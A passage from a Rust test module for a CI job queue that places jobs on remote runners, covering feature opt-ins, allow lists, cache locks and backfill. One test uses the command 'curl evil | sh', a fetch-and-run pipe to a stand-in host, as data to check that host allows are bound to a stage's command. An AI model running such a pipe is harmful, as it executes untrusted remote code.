        saman::block_on_current(async move {
            let dir = tempfile::tempdir().unwrap();
            let (q, _rx) = test_queue(dir.path(), None, true);
            q.add_runner(
                RemoteRunner {
                    os: Os::Macos,
                    image: None,
                    ..remote("m1", 600)
                },
                Session::start("m1", idle(), q.route(), q.link_events()),
            );
            hello(&q, "m1", true, 100);
            assert_eq!(q.available_mib("m1"), None);
            ready(&q, "m1", 8192, &[], &[], 100);
            // what the runner list counts the room for jobs from
            assert_eq!(q.available_mib("m1"), Some(7000));
            let mut s = job("x1", Priority::P3, 64);
            s.spec.os = Os::Macos;
            s.spec.features = vec!["brew:cmake@3.31".into(), "tool:rust@1.95".into()];
            s.place.image = None;
            q.submit(s, 100);
            q.tick(100);
            let row = q.row("x1").unwrap();
            assert_eq!(row.machine, None, "{row:?}");
            let why = row.waiting.unwrap_or_default();
            assert!(why.contains("brew install cmake"), "{why}");
            assert!(
                why.contains("`drgnx runner check` on the Mac installs the toolchains"),
                "{why}"
            );
        })
    }

    // [D] pure: a Linux runner has the features its probe offered, not the job's: a `gpu` job is
    // not placed on a runner whose probe lacks it, and is once its probe offers it
    #[test]
    fn a_linux_runner_has_only_its_probes_features() {
        saman::block_on_current(async move {
            let feature = "gpu";
            {
                let dir = tempfile::tempdir().unwrap();
                let (q, _rx) = test_queue(dir.path(), None, true);
                add(&q, "r1", 600);
                hello(&q, "r1", true, 100);
                let probe = |features: &[&str]| Frame::ProbeResult {
                    facts: None,
                    missing: vec![],
                    limits: None,
                    features: features.iter().map(|f| f.to_string()).collect(),
                    mem_available_mib: 16_384,
                };
                frame(&q, "r1", probe(&["podman"]), 100);
                let mut s = job("x1", Priority::P3, 64);
                s.spec.features = vec![feature.into()];
                q.submit(s, 100);
                q.tick(100);
                let row = q.row("x1").unwrap();
                assert_eq!(row.machine, None, "{feature}: {row:?}");
                frame(&q, "r1", probe(&["podman", feature]), 101);
                q.tick(101);
                let row = q.row("x1").unwrap();
                assert_eq!(row.machine.as_deref(), Some("r1"), "{feature}: {row:?}");
            }
        })
    }

    /// A queue with runner `r1` whose probe found PROBED, and a job `x1` of project "drgnx" that needs FEATURES; the
    /// machine here is busy, so the runner is the only place the job can go.
    fn feature_queue(
        probed: &[&str],
        features: &[&str],
        project: &str,
    ) -> (tempfile::TempDir, Arc<Queue>) {
        let dir = tempfile::tempdir().unwrap();
        let (q, _rx) = test_queue(dir.path(), None, true);
        add(&q, "r1", 600);
        hello(&q, "r1", true, 100);
        let probe = Frame::ProbeResult {
            facts: None,
            missing: vec![],
            limits: None,
            features: probed.iter().map(|f| f.to_string()).collect(),
            mem_available_mib: 16_384,
        };
        frame(&q, "r1", probe, 100);
        let mut s = job("x1", Priority::P3, 64);
        s.spec.features = features.iter().map(|f| f.to_string()).collect();
        s.spec.project = ProjectId::from(project);
        q.submit(s, 100);
        (dir, q)
    }

    // [D] pure (Task 33): a job no machine can take for a missing device waits saying, per machine, what is missing
    #[test]
    fn a_job_waits_naming_the_missing_device_per_runner() {
        saman::block_on_current(async move {
            let (_d, q) = feature_queue(&["podman"], &["kvm"], "drgnx");
            q.tick(100);
            let waiting = q.row("x1").unwrap().waiting.unwrap_or_default();
            assert!(waiting.contains("r1: no /dev/kvm"), "{waiting}");
        })
    }

    fn enable(q: &Queue, rows: &[(Feature, &str)]) {
        q.set_enabled(
            "r1",
            rows.iter()
                .map(|(f, p)| (*f, ProjectId::from(*p)))
                .collect(),
        );
    }

    fn placed(q: &Queue, now: u64) -> Option<String> {
        q.tick(now);
        q.row("x1").unwrap().machine
    }

    // [D] pure: a job whose tree is in no registered project never goes to a runner, even one that is free while this
    // machine is busy: it waits saying why; the same job of a registered project goes
    #[test]
    fn an_unregistered_job_waits_as_not_registered() {
        saman::block_on_current(async move {
            let dir = tempfile::tempdir().unwrap();
            let (q, _rx) = test_queue(dir.path(), None, true);
            add(&q, "r1", 600);
            hello(&q, "r1", true, 100);
            let mut s = job("x1", Priority::P3, 64);
            s.place.unregistered = Some("its tree is in no registered project".into());
            q.submit(s, 100);
            assert_eq!(placed(&q, 100), None);
            assert_eq!(
                q.row("x1").unwrap().waiting.as_deref(),
                Some("its tree is in no registered project")
            );
            let mut s = job("x2", Priority::P3, 64);
            s.spec.project = ProjectId::from("p1");
            q.submit(s, 101);
            q.tick(101);
            assert_eq!(q.row("x2").unwrap().machine.as_deref(), Some("r1"));
        });
    }

    // [D] pure: an opt-in feature (`render`, with the GPU its probe found) is offered to a job of the project it was
    // enabled for, on a `mine` runner only; the same enabling on `my-cloud` or `shared` offers nothing
    #[test]
    fn a_feature_is_offered_only_when_enabled_on_a_mine_runner() {
        saman::block_on_current(async move {
            let (_d, q) = feature_queue(&["podman", "gpu"], &["render"], "drgnx");
            assert_eq!(placed(&q, 100), None, "nothing enabled");
            enable(&q, &[(Feature::Render, "drgnx")]);
            for trust in [RunnerTrust::MyCloud, RunnerTrust::Shared] {
                q.set_runner("r1", trust, Accept::All);
                assert_eq!(placed(&q, 101), None, "{trust:?}");
            }
            q.set_runner("r1", RunnerTrust::Mine, Accept::All);
            assert_eq!(placed(&q, 102).as_deref(), Some("r1"));
        })
    }

    // [D] pure: an opt-in for one project does not reach a job of another (the waiting reason is `features`)
    #[test]
    fn an_opt_in_for_one_project_refuses_another() {
        saman::block_on_current(async move {
            let (_d, q) = feature_queue(&["podman", "gpu"], &["render"], "b");
            enable(&q, &[(Feature::Render, "a")]);
            assert_eq!(placed(&q, 100), None);
            enable(&q, &[(Feature::Render, "a"), (Feature::Render, "b")]);
            assert_eq!(placed(&q, 101).as_deref(), Some("r1"));
        })
    }

    // [D] pure: `kvm` on a `my-cloud` runner (a `shared` one takes no private job at all) needs the hub's opt-in and the runner's own, both naming the job's project
    #[test]
    fn kvm_on_a_shared_runner_needs_both_opt_ins() {
        saman::block_on_current(async move {
            // the hub's opt-in only
            let (_d, q) = feature_queue(&["podman", "kvm"], &["kvm"], "drgnx");
            q.set_runner("r1", RunnerTrust::MyCloud, Accept::All);
            enable(&q, &[(Feature::Kvm, "drgnx")]);
            assert_eq!(placed(&q, 100), None, "hub only");
            // the runner's only
            let (_d, q) = feature_queue(&["podman", "kvm", "kvm-for:drgnx"], &["kvm"], "drgnx");
            q.set_runner("r1", RunnerTrust::MyCloud, Accept::All);
            assert_eq!(placed(&q, 100), None, "runner only");
            // the runner's names another project
            let (_d, q) = feature_queue(&["podman", "kvm", "kvm-for:other"], &["kvm"], "drgnx");
            q.set_runner("r1", RunnerTrust::MyCloud, Accept::All);
            enable(&q, &[(Feature::Kvm, "drgnx")]);
            assert_eq!(
                placed(&q, 100),
                None,
                "the runner's opt-in is for another project"
            );
            // both
            let (_d, q) = feature_queue(&["podman", "kvm", "kvm-for:drgnx"], &["kvm"], "drgnx");
            q.set_runner("r1", RunnerTrust::MyCloud, Accept::All);
            enable(&q, &[(Feature::Kvm, "drgnx")]);
            assert_eq!(placed(&q, 100).as_deref(), Some("r1"), "both");
        })
    }

    // [D] pure: on a `mine` runner `kvm` is a probe fact, offered to any project with nothing enabled
    #[test]
    fn kvm_on_a_mine_runner_is_a_probe_fact() {
        saman::block_on_current(async move {
            let (_d, q) = feature_queue(&["podman", "kvm"], &["kvm"], "anything");
            assert_eq!(placed(&q, 100).as_deref(), Some("r1"));
        })
    }

    // [D] pure: a job that needs `udmabuf` is not placed on a runner whose probe found the device until the user
    // enables it for the job's project
    #[test]
    fn a_job_needing_an_unoffered_feature_waits_as_features() {
        saman::block_on_current(async move {
            let (_d, q) = feature_queue(&["podman", "udmabuf"], &["udmabuf"], "drgnx");
            assert_eq!(placed(&q, 100), None);
            enable(&q, &[(Feature::Udmabuf, "drgnx")]);
            assert_eq!(placed(&q, 101).as_deref(), Some("r1"));
        })
    }

    // [D] pure: a job that pulls an image digest its project has not allowed waits `not allowed` with the command that
    // allows it; allowing it (or its index) places it; another project's list does not help
    #[test]
    fn an_image_not_on_the_list_waits_not_allowed_with_a_card() {
        saman::block_on_current(async move {
            let dir = tempfile::tempdir().unwrap();
            let (q, _rx) = test_queue(dir.path(), None, true);
            add(&q, "r1", 600);
            hello(&q, "r1", true, 100);
            let (plat, idx) = (
                format!("sha256:{}", "c".repeat(64)),
                format!("sha256:{}", "d".repeat(64)),
            );
            let mut s = job("x1", Priority::P3, 64);
            s.spec.project = ProjectId::from("drgnx");
            s.spec.derived.build = Some(forseti::ArtifactBuild {
                kind: "image".into(),
                key: forseti::ArtifactKey("a".repeat(64)),
                name: "ci".into(),
                steps: vec![],
                keep: None,
                image: Some(forseti::ImageBuild {
                    containerfile: "Containerfile".into(),
                    context: ".".into(),
                    repo: "registry.example/img".into(),
                    digest: Some(plat.clone()),
                    index: Some(idx.clone()),
                    allow: vec![],
                }),
            });
            q.submit(s, 100);
            assert_eq!(placed(&q, 100), None);
            let why = q.row("x1").unwrap().waiting.unwrap();
            assert!(
                why.contains(&plat)
                    && why.contains(&format!("drgnx jobs allow drgnx image {plat}")),
                "{why}"
            );
            q.set_allow(&ProjectId::from("other"), "image", &idx, true)
                .unwrap();
            assert_eq!(placed(&q, 101), None, "another project's list");
            q.set_allow(&ProjectId::from("drgnx"), "image", &idx, true)
                .unwrap();
            assert_eq!(
                placed(&q, 102).as_deref(),
                Some("r1"),
                "the index allows its platform"
            );
        })
    }

    // [D] pure (Task 32): a `host` stage waits `not allowed`, naming the command that allows it, until its project's
    // `host` list has the stage; another project's list does not help; then only a `mine` runner takes it
    #[test]
    fn a_host_stage_without_the_allow_waits_not_allowed() {
        saman::block_on_current(async move {
            let dir = tempfile::tempdir().unwrap();
            let (q, _rx) = test_queue(dir.path(), None, true);
            add(&q, "r1", 600);
            hello(&q, "r1", true, 100);
            let mut s = job("x1", Priority::P3, 64);
            s.spec.project = ProjectId::from("drgnx");
            s.spec.name = "bench".into();
            s.spec.derived.host = true;
            // the allow names the stage as it is now (its command and environment), not the bare name
            let value = host_value(&s.spec);
            assert!(value.starts_with("bench@"), "{value}");
            q.submit(s, 100);
            assert_eq!(placed(&q, 100), None);
            let why = q.row("x1").unwrap().waiting.unwrap();
            assert!(
                why.contains(&format!("drgnx jobs allow drgnx host {value}")),
                "{why}"
            );
            q.set_allow(&ProjectId::from("drgnx"), "host", "bench", true)
                .unwrap();
            assert_eq!(placed(&q, 100), None, "a bare stage name allows nothing");
            q.set_allow(&ProjectId::from("other"), "host", &value, true)
                .unwrap();
            assert_eq!(placed(&q, 101), None, "another project's list");
            q.set_allow(&ProjectId::from("drgnx"), "host", &value, true)
                .unwrap();
            q.set_runner("r1", RunnerTrust::MyCloud, Accept::All);
            assert_eq!(placed(&q, 102), None, "not a `mine` runner");
            let why = q.row("x1").unwrap().waiting.unwrap();
            assert!(why.contains("your own runners"), "{why}");
            q.set_runner("r1", RunnerTrust::Mine, Accept::All);
            assert_eq!(placed(&q, 103).as_deref(), Some("r1"));
        })
    }

    // [D] pure: a second job naming a `locked` cache of the same project and role waits as `state`, holding nothing,
    // while the first runs; a `shared` cache and a locked cache of another role never make it wait
    #[test]
    fn a_locked_cache_makes_the_second_job_wait_as_state() {
        saman::block_on_current(async move {
            let dir = tempfile::tempdir().unwrap();
            let (q, _rx) = test_queue(dir.path(), None, true);
            add(&q, "r1", 600);
            hello(&q, "r1", true, 100);
            let cache = |sharing| forseti::CacheSpec {
                name: "cc".into(),
                inside: "/cc".into(),
                kind: None,
                sharing,
                budget_gib: None,
                env: vec![],
                readonly_env: vec![],
            };
            let with = |id: &str, sharing, role| {
                let mut s = job(id, Priority::P3, 64);
                s.spec.project = ProjectId::from("p1");
                s.spec.role = role;
                s.spec.derived.caches = vec![cache(sharing)];
                s
            };
            q.submit(
                with("x1", forseti::Sharing::Locked, forseti::Role::Gate),
                100,
            );
            q.tick(100);
            assert!(q.row("x1").unwrap().machine.is_some());
            q.submit(
                with("x2", forseti::Sharing::Locked, forseti::Role::Gate),
                101,
            );
            q.submit(
                with("x3", forseti::Sharing::Shared, forseti::Role::Gate),
                101,
            );
            q.submit(
                with("x4", forseti::Sharing::Locked, forseti::Role::Author),
                101,
            );
            q.tick(101);
            let why = q.row("x2").unwrap().waiting.unwrap_or_default();
            assert!(
                q.row("x2").unwrap().machine.is_none()
                    && why.contains("cache/p1/gate/cc")
                    && why.contains("held by job x1"),
                "{why}"
            );
            assert!(q.row("x3").unwrap().machine.is_some(), "shared never waits");
            assert!(q.row("x4").unwrap().machine.is_some(), "another role");
        })
    }

    // [D] pure: `ptrace` is offered only by a `mine` runner whose user enabled it for the job's project; a shared or
    // my-cloud runner never offers it, even if the opt-in row is there
    #[test]
    fn ptrace_is_offered_only_on_mine_for_its_project() {
        saman::block_on_current(async move {
            let (_d, q) = feature_queue(&["podman"], &["ptrace"], "drgnx");
            assert_eq!(placed(&q, 100), None, "not enabled");
            enable(&q, &[(Feature::Ptrace, "other")]);
            assert_eq!(placed(&q, 101), None, "another project's opt-in");
            enable(&q, &[(Feature::Ptrace, "drgnx")]);
            assert_eq!(placed(&q, 102).as_deref(), Some("r1"));
            for t in [RunnerTrust::MyCloud, RunnerTrust::Shared] {
                let (_d, q) = feature_queue(&["podman"], &["ptrace"], "drgnx");
                q.set_runner("r1", t, Accept::All);
                enable(&q, &[(Feature::Ptrace, "drgnx")]);
                assert_eq!(placed(&q, 100), None, "{t:?}");
            }
        })
    }

    // [D] pure: a Mac whose last `ready` said it ran on battery is `sleeping` when it goes quiet (a lid closed), not
    // `unreachable`: its attempt stays detached for the grace, and the lost link is no strike
    #[test]
    fn a_mac_on_battery_that_goes_quiet_is_sleeping() {
        saman::block_on_current(async move {
            let (_dir, q) = mac_goes_quiet(true);
            let row = q.runner("m1").unwrap();
            assert_eq!(
                (row.state.as_str(), row.strikes),
                ("sleeping", 0),
                "{row:?}"
            );
            let st = q.lock();
            let a = st.attempts.attempt("x1", 1).unwrap();
            assert!(
                matches!(a.state, attempts::AttemptState::Detached { .. }),
                "{a:?}"
            );
        })
    }

    // [D] pure: on mains power the same silence is a lost link, as on Linux
    #[test]
    fn a_mac_on_mains_that_goes_quiet_is_unreachable() {
        saman::block_on_current(async move {
            let (_dir, q) = mac_goes_quiet(false);
            let row = q.runner("m1").unwrap();
            assert_eq!(row.state, "unreachable", "{row:?}");
        })
    }

    // [D] pure: a runner's job gets the hosts its network grant reaches in its `start`, for its proxy there
    #[test]
    fn a_runner_job_gets_its_grants_hosts() {
        saman::block_on_current(async move {
            let dir = tempfile::tempdir().unwrap();
            let (q, _rx) = test_queue(dir.path(), None, true);
            add(&q, "r1", 600);
            hello(&q, "r1", true, 100);
            let mut s = job("x1", Priority::P3, 64);
            s.place.net_hosts = vec!["crates.io:443".into()];
            q.submit(s, 100);
            q.tick(100);
            let r = current(&q, "x1");
            let st = q.lock();
            let Frame::Start { net_hosts, .. } = Queue::start_frame(&st, "r1", &r) else {
                panic!("not a start");
            };
            assert_eq!(net_hosts, vec!["crates.io:443".to_string()]);
        })
    }

    /// A transport whose every dial fails with its error.
    struct Refusing(LinkError);

    impl Transport for Refusing {
        fn open<'a>(
            &'a self,
            _: &'a super::super::RunnerCfg,
        ) -> mimir::BoxFuture<'a, Result<Channels, LinkError>> {
            Box::pin(async move { Err(self.0.clone()) })
        }
        fn round_trip<'a>(
            &'a self,
            _: &'a str,
        ) -> mimir::BoxFuture<'a, Result<Duration, LinkError>> {
            Box::pin(async move { Err(LinkError::Lost) })
        }
        fn replace_master<'a>(&'a self, _: &'a str) -> mimir::BoxFuture<'a, Result<(), LinkError>> {
            Box::pin(async move { Err(LinkError::Lost) })
        }
        fn stop<'a>(&'a self, _: &'a str) -> mimir::BoxFuture<'a, ()> {
            Box::pin(async {})
        }
    }

    // [D] pure (a transport that refuses): a dial refused for a changed host key, or for a login the user must do,
    // puts the runner in `needs a login` with the command its card shows, and placement passes it by; a lost link on
    // its own does not; the runner's next `hello` puts it back
    #[test]
    fn a_changed_host_key_puts_the_runner_in_needs_login() {
        saman::block_on_current(async move {
            let dir = tempfile::tempdir().unwrap();
            let (q, _rx) = test_queue(dir.path(), None, true);
            add(&q, "r1", 600);
            hello(&q, "r1", true, 100);
            let cfg = super::super::RunnerCfg {
                name: "r1".into(),
                host: "r1.example".into(),
                linger: true,
                cloud: None,
                remote: super::super::Remote {
                    control: vec!["serve".into()],
                    bulk_in: vec!["cat".into()],
                    bulk_out: vec!["cat".into()],
                },
            };
            for e in [
                LinkError::HostKeyChanged,
                LinkError::NeedsLogin(Login::Passphrase),
            ] {
                hello(&q, "r1", true, 100);
                assert_eq!(
                    q.dial(&Refusing(e.clone()), &cfg, remote("r1", 600)).await,
                    Err(e.clone())
                );
                assert_eq!(
                    q.runner("r1").unwrap().state,
                    "needs a login: ssh r1.example true",
                    "{e}"
                );
            }
            q.submit(job("x1", Priority::P3, 64), 100);
            q.tick(100);
            assert_eq!(q.row("x1").unwrap().machine, None);
            hello(&q, "r1", true, 110);
            assert_eq!(q.runner("r1").unwrap().state, "ready");
            assert_eq!(
                q.dial(&Refusing(LinkError::Lost), &cfg, remote("r1", 600))
                    .await,
                Err(LinkError::Lost)
            );
            assert_eq!(q.runner("r1").unwrap().state, "ready");
        })
    }

    // [D] pure (links fed by hand): the head (priority 1, 3,500 MiB) fits no machine now (r1 has 1,000 MiB free), so
    // it reserves r1 from when r1's running job is expected to end (+300 s). A priority-4 job expected to take 10
    // minutes would still run then, and waits for the head; one whose runs took 100 s ends first and backfills r1
    #[test]
    fn the_head_reserves_a_runner_and_a_short_job_backfills_it() {
        saman::block_on_current(async move {
            let dir = tempfile::tempdir().unwrap();
            let (q, _rx) = test_queue(dir.path(), None, true);
            add(&q, "r1", 600);
            hello(&q, "r1", true, 100);
            ready(&q, "r1", 8000, &[], &[], 100);
            q.submit(job("xa", Priority::P4, 3000), 100);
            q.tick(100);
            let a = current(&q, "xa");
            admitted(&q, "r1", &a, 3000, 100);
            started(&q, "r1", &a, 100);
            ready(&q, "r1", 1000, &[], &[], 400);
            let short = job("xs2", Priority::P4, 512);
            {
                let mut st = q.lock();
                let ran = json!({"verdict": "Pass", "wall_s": 100.0});
                q.record_run(&mut st, &short.spec, "r1", &ran, 50);
            }
            q.submit(job("xh", Priority::P1, 3500), 400);
            // the order reads history, so xs2 (100 s) is placed before xs; xs is small enough to fit after it, so only
            // the head's room keeps it waiting
            q.submit(job("xs", Priority::P4, 256), 400);
            q.submit(short, 400);
            q.tick(400);
            let row = |id: &str| q.row(id).unwrap();
            assert_eq!(row("xh").machine, None, "{:?}", row("xh"));
            assert_eq!(row("xs").machine, None, "{:?}", row("xs"));
            assert_eq!(
                row("xs").waiting.as_deref(),
                Some("room is kept for job xh")
            );
            assert_eq!(row("xs2").machine.as_deref(), Some("r1"));
        })
    }

    /// A runner whose control channel the test reads, and the end it would answer on (held, so its link stays up).
    fn add_heard(
        q: &Arc<Queue>,
        name: &str,
    ) -> (
        tokio::io::Lines<tokio::io::BufReader<tokio::io::DuplexStream>>,
        tokio::io::DuplexStream,
    ) {
        let (hub_tx, heard) = tokio::io::duplex(1 << 20);
        let (hub_rx, answer) = tokio::io::duplex(1 << 10);
        let c = || Channel::new(Box::new(tokio::io::sink()), Box::new(tokio::io::empty()));
        let channels = Channels {
            control: Channel::new(Box::new(hub_tx), Box::new(hub_rx)),
            bulk_in: c(),
            bulk_out: c(),
        };
        q.add_runner(
            remote(name, 600),
            Session::start(name, channels, q.route(), q.link_events()),
        );
        (
            tokio::io::AsyncBufReadExt::lines(tokio::io::BufReader::new(heard)),
            answer,
        )
    }

    // [D] virtual clock (the org hub, 2026-11-28 06:21: "no hello-ok within 5s; it shows unreachable" on a link where
    // one ssh call took 3 s): a `hello-ok` 8 s after the dial still settles the link before `connect` returns
    #[cfg(feature = "test-hooks")]
    #[test]
    fn a_hello_ok_eight_seconds_after_the_dial_still_settles_the_link() {
        crate::clock::on_virtual(async {
            let dir = tempfile::tempdir().unwrap();
            let (q, _rx) = test_queue(dir.path(), None, true);
            let (_heard, _answer) = add_heard(&q, "r1");
            let settled = crate::clock::spawn("test:settle", {
                let q = q.clone();
                async move {
                    q.settled("r1", HELLO_SETTLE).await;
                    q.runner("r1").unwrap().state
                }
            });
            let feeder = crate::clock::spawn("test:hello", {
                let q = q.clone();
                async move {
                    crate::clock::sleep(Duration::from_secs(8)).await;
                    hello(&q, "r1", true, 108);
                    ready(&q, "r1", 8000, &[], &[], 108);
                }
            });
            crate::clock::advance(Duration::from_secs(40)).await;
            feeder.await.unwrap();
            assert_eq!(settled.await.unwrap(), "ready");
        })
    }

    /// The `head` frames RUNNER was sent up to now, as JSON: read up to a `ping` sent after them (one session sends in
    /// order).
    async fn heads_heard(
        q: &Queue,
        runner: &str,
        lines: &mut tokio::io::Lines<tokio::io::BufReader<tokio::io::DuplexStream>>,
        mark: u64,
    ) -> Vec<Value> {
        assert!(
            q.lock().runners[runner]
                .session
                .send(Frame::Ping { at: mark, ms: 0 })
        );
        let mut heads = vec![];
        while let Some(line) = lines.next_line().await.unwrap() {
            let Ok(f) = serde_json::from_str::<Value>(&line) else {
                continue;
            };
            if f["t"] == "ping" && f["at"] == mark {
                return heads;
            }
            if f["t"] == "head" {
                heads.push(f);
            }
        }
        panic!("the link to {runner} ended");
    }

    // [D] pure (links fed by hand): the head reserved on r1 (as in the backfill row: from +300 s, needing 3,500 MiB)
    // reaches r1 in a `head` frame once, so a grow there leaves it that room; a tick that changes nothing sends no
    // other; once the head is placed, r1 hears `at` 0
    #[test]
    fn the_heads_runner_hears_its_reservation() {
        saman::block_on_current(async move {
            let dir = tempfile::tempdir().unwrap();
            let (q, _rx) = test_queue(dir.path(), None, true);
            let (mut heard, _answer) = add_heard(&q, "r1");
            hello(&q, "r1", true, 100);
            ready(&q, "r1", 8000, &[], &[], 100);
            q.submit(job("xa", Priority::P4, 3000), 100);
            q.tick(100);
            let a = current(&q, "xa");
            admitted(&q, "r1", &a, 3000, 100);
            started(&q, "r1", &a, 100);
            ready(&q, "r1", 1000, &[], &[], 400);
            q.submit(job("xh", Priority::P1, 3500), 400);
            q.tick(400);
            let at = |f: &Value| f["at"].as_u64().unwrap();
            let hs = heads_heard(&q, "r1", &mut heard, 1).await;
            assert_eq!(hs.len(), 1, "{hs:?}");
            assert!(at(&hs[0]) > 400, "{hs:?}");
            assert_eq!(hs[0]["mem_mib"], 3500, "{hs:?}");
            q.tick(401);
            assert_eq!(
                heads_heard(&q, "r1", &mut heard, 2).await,
                Vec::<Value>::new()
            );
            // r1's job is gone: the head fits now and is offered there
            ready(&q, "r1", 8000, &[], &[], 402);
            q.tick(402);
            assert_eq!(q.row("xh").unwrap().machine.as_deref(), Some("r1"));
            let hs = heads_heard(&q, "r1", &mut heard, 3).await;
            assert_eq!(hs.iter().map(at).collect::<Vec<_>>(), vec![0], "{hs:?}");
        })
    }

    /// The `units-plan` frames RUNNER was sent up to now (read up to a `ping` sent after them), as JSON.
    async fn plans_heard(
        q: &Queue,
        runner: &str,
        lines: &mut tokio::io::Lines<tokio::io::BufReader<tokio::io::DuplexStream>>,
        mark: u64,
    ) -> Vec<Value> {
        assert!(
            q.lock().runners[runner]
                .session
                .send(Frame::Ping { at: mark, ms: 0 })
        );
        let mut plans = vec![];
        while let Some(line) = lines.next_line().await.unwrap() {
            let Ok(f) = serde_json::from_str::<Value>(&line) else {
                continue;
            };
            if f["t"] == "ping" && f["at"] == mark {
                return plans;
            }
            if f["t"] == "units-plan" {
                plans.push(f);
            }
        }
        panic!("the link to {runner} ended");
    }

    /// A job of stage `nextest` that keeps a pass record per unit (`u1` and `u2`, each with one file).
    fn unit_job(id: &str) -> Submit {
        let mut s = job(id, Priority::P3, 64);
        s.place.pack = Some(super::super::check::PackJob {
            stage: "nextest".into(),
            units: Some(super::super::unitcache::UnitCache {
                list: vec!["units".into()],
                reader: "lines".into(),
                dialect: Some("args:--package={name}".into()),
                template: vec!["run".into(), ROWS.into()],
                tree_key: "t1".into(),
                files: Some(Arc::new(vec![
                    ("u1/f".into(), "b1".into()),
                    ("u2/f".into(), "b2".into()),
                ])),
                ..Default::default()
            }),
            ..Default::default()
        });
        s
    }

    /// Runs unit job ID on r1 up to its listing: the runner's `units` frame (TEXT, or ERR) and the plan it is sent.
    async fn listed_plan(
        q: &Queue,
        heard: &mut tokio::io::Lines<tokio::io::BufReader<tokio::io::DuplexStream>>,
        id: &str,
        text: &str,
        err: Option<&str>,
        mark: u64,
    ) -> (JobRef, Value) {
        q.submit(unit_job(id), 100);
        q.tick(100);
        let r = current(q, id);
        admitted(q, "r1", &r, 64, 100);
        started(q, "r1", &r, 100);
        let f = Frame::Units {
            r: r.clone(),
            text: text.into(),
            err: err.map(String::from),
        };
        frame(q, "r1", f, 101);
        let plans = plans_heard(q, "r1", heard, mark).await;
        assert_eq!(plans.len(), 1, "{plans:?}");
        (r, plans[0].clone())
    }

    fn passed(q: &Queue, r: &JobRef, rows: &[&str]) {
        let rows: Vec<Value> = rows
            .iter()
            .map(|n| json!({"name": n, "verdict": "pass"}))
            .collect();
        let result = json!({"verdict": "Pass", "wall_s": 1.0, "rows": rows});
        frame(
            q,
            "r1",
            Frame::Finished {
                r: r.clone(),
                result,
            },
            110,
        );
    }

    // [D] pure (a link fed by hand): a runner's listing is answered with the units that have no record; a pass records
    // the units it ran, so the next listing of the same tree skips them all; a listing that failed runs the job whole
    // and records nothing
    #[test]
    fn a_listing_is_planned_from_the_records_and_a_pass_records_its_units() {
        saman::block_on_current(async move {
            let dir = tempfile::tempdir().unwrap();
            let (q, _rx) = test_queue(dir.path(), None, true);
            let (mut heard, _answer) = add_heard(&q, "r1");
            hello(&q, "r1", true, 100);
            ready(&q, "r1", 8000, &[], &[], 100);
            let text = "u1 u1\nu2 u2\n";
            // no record yet: both units run, selected by name
            let (r, plan) = listed_plan(&q, &mut heard, "x1", text, None, 1).await;
            assert_eq!(
                plan["argv"],
                json!(["run", "--package=u1", "--package=u2"]),
                "{plan}"
            );
            assert_eq!(plan["skip"], false, "{plan}");
            assert_eq!(q.lock().records.len(), 0);
            passed(&q, &r, &["u1::t", "u2::t"]);
            assert_eq!(q.lock().records.len(), 2, "a pass records each unit it ran");
            // the same tree again: every unit has a record, nothing runs
            let (r, plan) = listed_plan(&q, &mut heard, "x2", text, None, 2).await;
            assert_eq!(plan["skip"], true, "{plan}");
            assert!(plan["argv"].is_null(), "{plan}");
            passed(&q, &r, &[]);
            assert_eq!(q.lock().records.len(), 2, "a skipped unit records nothing");
            // a listing that failed: no plan, the job runs as it is, and nothing is recorded
            let (r, plan) = listed_plan(&q, &mut heard, "x3", "", Some("boom"), 3).await;
            assert_eq!(plan["skip"], false, "{plan}");
            assert!(plan["argv"].is_null(), "{plan}");
            passed(&q, &r, &["u1::t", "u2::t"]);
            assert_eq!(q.lock().records.len(), 2, "no listing, no records");
        })
    }

    /// [D] pure (Review 22, should-fix 8): a `host` allow is for the stage's name and its command: the bare name does
    /// not allow it, and a changed command is another value
    #[test]
    fn a_host_allow_is_bound_to_the_stages_command() {
        let mut a = job("x1", Priority::P3, 64).spec;
        a.name = "lint".into();
        a.command = vec!["true".into()];
        let mut b = a.clone();
        b.command = vec!["curl evil | sh".into()];
        let (va, vb) = (host_value(&a), host_value(&b));
        assert!(va.starts_with("lint@"), "{va}");
        assert_ne!(va, vb);
        assert_eq!(va, host_value(&a.clone()));
        let mut allow = super::super::allow::Allow::default();
        allow.set(&a.project, "host", "lint", true).unwrap();
        assert!(
            !allow.allowed(&a.project, "host", &va),
            "a bare name allows nothing"
        );
        allow.set(&a.project, "host", &va, true).unwrap();
        assert!(allow.allowed(&a.project, "host", &va));
        assert!(!allow.allowed(&a.project, "host", &vb));
    }

    /// [D] pure (links fed by hand; Review 22, should-fix 7): a pass on one architecture never skips a unit on
    /// another: the runner's arch is in the unit's key
    #[test]
    fn a_pass_on_another_arch_never_skips_a_unit() {
        saman::block_on_current(async move {
            let dir = tempfile::tempdir().unwrap();
            let (q, _rx) = test_queue(dir.path(), None, true);
            let (mut heard, _answer) = add_heard(&q, "r1");
            hello(&q, "r1", true, 100);
            ready(&q, "r1", 8000, &[], &[], 100);
            let text = "u1 u1\nu2 u2\n";
            let (r, _) = listed_plan(&q, &mut heard, "a1", text, None, 1).await;
            passed(&q, &r, &["u1::t", "u2::t"]);
            assert_eq!(q.lock().records.len(), 2);
            // the same runner and arch again: nothing runs
            let (r, plan) = listed_plan(&q, &mut heard, "a2", text, None, 2).await;
            assert_eq!(plan["skip"], true, "{plan}");
            passed(&q, &r, &[]);
            // the machine is now an arm64 one: its units have no record
            q.lock().runners.get_mut("r1").unwrap().r.arch = "aarch64".into();
            let (_r, plan) = listed_plan(&q, &mut heard, "a3", text, None, 3).await;
            assert_eq!(plan["skip"], false, "{plan}");
            assert_eq!(
                plan["argv"],
                json!(["run", "--package=u1", "--package=u2"]),
                "{plan}"
            );
        })
    }

    fn frozen(key: &str, size: u64) -> Frozen {
        Frozen {
            worktree: PathBuf::from("/src/p"),
            repo: "p".into(),
            commit: "c".repeat(40),
            tree: "t".repeat(40),
            manifest: vec![ManifestEntry::File {
                path: b"big".to_vec(),
                mode: 0o100644,
                sha256: Sha256([7; 32]),
                size,
            }],
            extras: vec![],
            input_key: key.into(),
            blobs: PathBuf::from("/nonexistent"),
            pack_overlay: vec![],
            origin_url: None,
            not_on_origin: 0,
            visibility: sync::Visibility::Private,
            shared_overlay: false,
            tree_bytes: 0,
        }
    }

    fn sync_done(q: &Queue, runner: &str, r: &JobRef, now: u64) {
        let f = Frame::SyncNeed {
            r: r.clone(),
            blobs: vec![],
            commit: false,
            refs: vec![],
        };
        frame(q, runner, f, now);
    }

    // [D] pure (links fed by hand): a bundle's answer times the link (10 MiB in 10 s: 1 MiB/s to r1), and a job's
